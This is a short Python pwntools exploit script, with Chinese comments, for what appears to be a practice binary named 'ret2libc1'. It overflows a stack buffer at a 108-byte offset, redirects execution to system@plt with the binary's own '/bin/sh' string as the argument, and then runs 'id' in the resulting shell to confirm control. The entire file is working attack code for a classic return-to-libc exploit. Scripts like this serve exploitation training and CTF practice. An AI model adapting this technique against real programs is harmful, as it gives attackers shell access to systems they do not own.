#!/usr/bin/env python3
"""ret2libc1：调用 system@plt，参数用 .rodata 里现成的 "/bin/sh"。

32 位 cdecl：system 的参数在 [esp+4]，所以返回地址处要再垫 4 字节占位。
"""
from pwn import *

context.log_level = "info"
context.arch = "i386"
context.os = "linux"

BIN = "./bin/ret2libc1"
OFFSET = 108

elf = ELF(BIN)
system_plt = elf.plt["system"]
binsh = next(elf.search(b"/bin/sh"))
log.success("system@plt = %#x, \"/bin/sh\" = %#x" % (system_plt, binsh))

payload = flat(b"A" * OFFSET, system_plt, 0xDEADBEEF, binsh)
log.info("payload = %d bytes" % len(payload))

p = process(BIN)
p.recv(timeout=0.3)
p.sendline(payload)

p.sendline(b"id; echo RET2LIBC1_OK")
print(p.recvall(timeout=2).decode("utf-8", "replace"))
